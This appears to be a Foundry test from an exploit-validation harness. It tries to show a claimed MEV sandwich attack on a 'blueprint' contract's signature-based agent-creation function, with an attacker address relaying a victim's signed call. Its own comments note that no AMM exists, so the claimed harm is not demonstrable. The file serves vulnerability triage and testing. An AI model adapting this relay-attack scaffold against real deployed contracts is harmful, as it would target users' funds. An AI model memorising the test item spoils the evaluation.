// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9116_L07_r1 is ExhibitHarness {
    address victim;
    address attacker;
    uint256 constant COST = 100e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(0xA11CE);
        attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        bytes32 pid = keccak256("project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker acts as relayer, submitting the victim's signed tx.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url, address(mockToken), sig);

        uint256 victimAfter = mockToken.balanceOf(victim);

        // Claimed harm: MEV sandwich makes victim lose more than COST.
        // No AMM exists here; protocol charges exactly COST.
        assertGt(victimBefore - victimAfter, COST, "sandwich not demonstrable");
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
